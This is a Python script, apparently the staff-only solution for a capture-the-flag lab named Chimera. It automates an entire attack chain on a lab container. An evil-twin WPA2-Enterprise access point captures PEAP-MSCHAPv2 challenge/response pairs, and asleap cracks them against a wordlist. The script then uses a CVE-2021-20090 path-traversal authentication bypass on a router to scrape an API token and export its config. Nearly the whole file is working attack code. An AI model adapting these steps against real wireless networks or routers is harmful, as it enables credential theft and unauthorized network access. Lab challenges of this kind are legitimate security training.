#!/usr/bin/env python3
"""
Chimera — end-to-end PoC (STAFF ONLY)

Usage:  python3 exploit.py <target_ip>

Target IP is the lab's container IP (10.13.N.10 over the OVERPASS VPN, or
127.0.0.1 if testing a direct `docker run`).

Attack chain:
  1. SSH to ctf@target with password `ctfplayer`.
  2. `sudo ctf-airmon start wlan1` — put the attack iface in monitor mode.
  3. `sudo ctf-eviltwin ArcTech_Corp 6` in the background — stand up an evil
     WPA2-Enterprise AP that captures PEAP-MSCHAPv2 challenge/response from
     the corporate client (wlan2) when it tries to associate.
  4. Watch /home/ctf/wpe_capture.log for an AUTH_BLOB_v2 line; base64-decode
     and parse the `asleap -C <chal> -R <resp>` fields out of it.
  5. asleap -C <chal> -R <resp> -W /home/ctf/wordlists/corp_wordlist.txt
     recovers the corporate password.
  6. `sudo ctf-connect johnsmith <pass>` joins the real ArcTech_Corp AP and
     DHCP hands wlan1 a 192.168.100.x address.
  7. Pull the admin page via CVE-2021-20090 path traversal and scrape the
     API token displayed on it.
  8. GET /images/../api/v1/config/export with X-API-Token and X-Device-MAC
     (router MAC comes from `arp -n 192.168.100.1`).
  9. ROT13-decode config_data -> the flag. Print it.

The script prints the flag it recovered on stdout as the last line. If any
stage fails it exits non-zero with a human-readable error.
"""
import argparse, base64, codecs, json, re, sys, time
import subprocess

CORP_USER   = "johnsmith"
ROUTER_IP   = "192.168.100.1"
PASSWORD    = "ctfplayer"

def run_ssh(host, cmd, timeout=30, check=True):
    """Run a single command over sshpass+ssh. Returns stdout."""
    full = [
        "sshpass", "-p", PASSWORD,
        "ssh", "-o", "StrictHostKeyChecking=no",
               "-o", "UserKnownHostsFile=/dev/null",
               "-o", "LogLevel=ERROR",
               "-o", "ConnectTimeout=10",
               f"ctf@{host}", cmd,
    ]
    r = subprocess.run(full, capture_output=True, text=True, timeout=timeout)
    if check and r.returncode != 0:
        raise RuntimeError(f"ssh `{cmd}` failed:\n  stdout: {r.stdout}\n  stderr: {r.stderr}")
    return r.stdout

def wait_log(host, path, pattern, timeout=120):
    """Poll a remote file for a regex match."""
    deadline = time.time() + timeout
    rx = re.compile(pattern)
    while time.time() < deadline:
        try:
            out = run_ssh(host, f"test -f {path} && cat {path} 2>/dev/null || true", check=False)
        except Exception:
            out = ""
        m = rx.search(out)
        if m:
            return m, out
        time.sleep(3)
    raise RuntimeError(f"timeout waiting for /{pattern}/ in {path}")

_FAKE_CHALLENGES = {"aabbccddeeff0011", "1122334455667788"}

def parse_auth_blob(log_text):
    """Scan for all AUTH_BLOB_v2 lines, skip the two salted fakes, return the
    most-recent real {user, challenge, response}."""
    blobs = re.findall(r"AUTH_BLOB_v2:\s*([A-Za-z0-9+/=]+)", log_text)
    if not blobs:
        raise RuntimeError("no AUTH_BLOB_v2 marker in capture log")
    for raw in reversed(blobs):
        try:
            payload = json.loads(base64.b64decode(raw).decode())
        except Exception:
            continue
        chal = payload.get("c")
        resp = payload.get("r")
        user = payload.get("u") or CORP_USER
        if chal and resp and chal not in _FAKE_CHALLENGES:
            return user, chal, resp
    raise RuntimeError("only the two salted fake blobs were present")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host", help="target container IP (10.13.N.10 or 127.0.0.1)")
    args = ap.parse_args()
    host = args.host

    print(f"[*] SSH probe to ctf@{host}")
    whoami = run_ssh(host, "whoami").strip()
    assert whoami == "ctf", f"unexpected user: {whoami!r}"

    print("[*] Stage 1: put wlan1 in monitor mode")
    run_ssh(host, "sudo /usr/local/sbin/ctf-airmon start wlan1 2>&1 | tail -5", timeout=30)

    print("[*] Stage 2: start evil-twin on channel 6 (background)")
    # The redirect is opened by the ctf shell before sudo runs, so the
    # resulting file is ctf-owned even though hostapd-wpe writes to it as root.
    run_ssh(host,
            "rm -f /tmp/evil.out && touch /tmp/evil.out && "
            "(nohup sudo -n /usr/local/sbin/ctf-eviltwin ArcTech_Corp 6 "
            ">> /tmp/evil.out 2>&1 < /dev/null &)",
            timeout=20)

    print("[*] Stage 3: wait for corporate client (wlan2) to associate "
          "and leak PEAP-MSCHAPv2 challenge/response "
          "(this can take up to ~180s — three fake blobs land first, "
          "then real ones trickle in on each reconnect)")
    # Need at least the two salted fakes plus one real capture.
    deadline = time.time() + 300
    log_text = ""
    while time.time() < deadline:
        log_text = run_ssh(host, "cat /tmp/evil.out 2>/dev/null || true", check=False)
        try:
            parse_auth_blob(log_text)   # succeeds only once a real blob exists
            break
        except RuntimeError:
            time.sleep(4)
    else:
        raise RuntimeError("no real AUTH_BLOB_v2 captured within 300s")
    user, chal, resp = parse_auth_blob(log_text)
    print(f"    captured: user={user} chal={chal} resp={resp}")

    print("[*] Stage 4: crack with asleap + corp_wordlist.txt")
    colon = lambda h: h if ":" in h else ":".join(h[i:i + 2] for i in range(0, len(h), 2))  # asleap wants aa:bb:..
    chal, resp = colon(chal), colon(resp)
    asleap_out = run_ssh(host,
        f"asleap -C {chal} -R {resp} "
        f"-W /home/ctf/wordlists/corp_wordlist.txt 2>&1 | tail -20",
        timeout=120)
    m = re.search(r"password:\s*(\S+)", asleap_out)
    if not m:
        raise RuntimeError(f"asleap did not recover a password:\n{asleap_out}")
    password = m.group(1)
    print(f"    recovered password: {password}")

    print("[*] Stage 5: stop evil-twin, join the real ArcTech_Corp AP")
    run_ssh(host, "sudo pkill -f hostapd-wpe || true; sleep 2", check=False)
    run_ssh(host,
        f"(nohup sudo -n /usr/local/sbin/ctf-connect {user} {password} "
        f"> /tmp/conn.out 2>&1 < /dev/null &)", timeout=20)

    print("[*] Stage 6: wait for DHCP lease on wlan1 (192.168.100.10-50)")
    deadline = time.time() + 60
    my_ip = None
    while time.time() < deadline:
        out = run_ssh(host, "ip -4 -o addr show dev wlan1 | awk '{print $4}'", check=False)
        m = re.search(r"192\.168\.100\.(\d+)", out)
        if m and 10 <= int(m.group(1)) <= 50:
            my_ip = m.group(0); break
        time.sleep(2)
    if not my_ip:
        raise RuntimeError("did not receive a 192.168.100.x DHCP lease on wlan1")
    print(f"    wlan1 got {my_ip}")

    print("[*] Stage 7: discover the router MAC via ARP")
    arp = run_ssh(host, f"arp -n {ROUTER_IP} || ip neigh show {ROUTER_IP}", check=False)
    mac_m = re.search(r"([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})", arp)
    if not mac_m:
        raise RuntimeError(f"could not learn router MAC from ARP:\n{arp}")
    router_mac = mac_m.group(1).lower()
    print(f"    router MAC: {router_mac}")

    print("[*] Stage 8: bypass admin auth (CVE-2021-20090) and scrape API token")
    admin_body = run_ssh(host,
        f"curl -s --path-as-is --interface {my_ip} 'http://{ROUTER_IP}/images/../admin'",
        timeout=20)
    tok_m = re.search(r"token-value[^>]*>\s*([0-9a-f]{16,64})\s*<", admin_body)
    if not tok_m:
        raise RuntimeError("could not scrape API token from admin page")
    api_token = tok_m.group(1)
    print(f"    API token: {api_token}")

    print("[*] Stage 9: GET /images/../api/v1/config/export with token + MAC")
    export_body = run_ssh(host,
        f"curl -s --path-as-is --interface {my_ip} "
        f"-H 'X-API-Token: {api_token}' "
        f"-H 'X-Device-MAC: {router_mac}' "
        f"'http://{ROUTER_IP}/images/../api/v1/config/export'",
        timeout=20)
    data = json.loads(export_body)
    rot13 = data.get("config_data", "")
    flag = codecs.decode(rot13, "rot_13")

    print()
    print("================ FLAG ================")
    print(flag)
    print("======================================")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"[-] FAILED: {e}", file=sys.stderr)
        sys.exit(1)
